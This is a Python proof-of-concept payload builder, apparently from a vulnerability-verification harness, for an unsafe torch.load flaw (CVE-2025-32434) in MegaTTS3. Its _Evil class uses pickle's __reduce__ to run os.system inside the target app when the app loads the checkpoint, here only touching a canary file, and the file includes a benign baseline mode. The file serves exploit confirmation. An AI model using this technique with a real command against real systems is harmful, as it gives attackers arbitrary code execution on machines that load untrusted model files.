"""PoC payload BUILDER for CVE-2025-32434 / unsafe torch.load against MegaTTS3.

transport=file => a payload builder, NOT a client: it writes the malicious
checkpoint BYTES to stdout and exits. V_dyn captures stdout, writes it to a temp
file, and hands the path to the app in MEGATTS3_CKPT. It must not load the
checkpoint or create the side-effect itself.

STDLIB ONLY (no torch import — see finding F07). torch.load's non-zip path
(`_legacy_load`) calls `pickle.load` as its FIRST operation, which runs an
object's `__reduce__` before any torch magic-number check. So a plain
`pickle.dumps(Evil())` fires `os.system` inside the app's torch.load exactly like
a torch.save artefact would, without importing torch here (which would dlopen
native libs and trip the poc_client audit).

  --benign : emit a harmless pickle (no __reduce__), so the benign baseline run
             reaches torch.load with no code execution.
"""
import os
import pickle
import sys

WATCH = "/tmp/vexds_watch"
CANARY = WATCH + "/vexds_hit_megatts3"


class _Evil:
    def __reduce__(self):
        # runs inside the app's torch.load (pickle.load), not here.
        return (os.system, ("touch " + CANARY,))


def main() -> None:
    benign = "--benign" in sys.argv[1:]
    obj = {"state_dict": {}} if benign else _Evil()
    sys.stdout.buffer.write(pickle.dumps(obj, protocol=2))
    sys.stdout.buffer.flush()


if __name__ == "__main__":
    main()
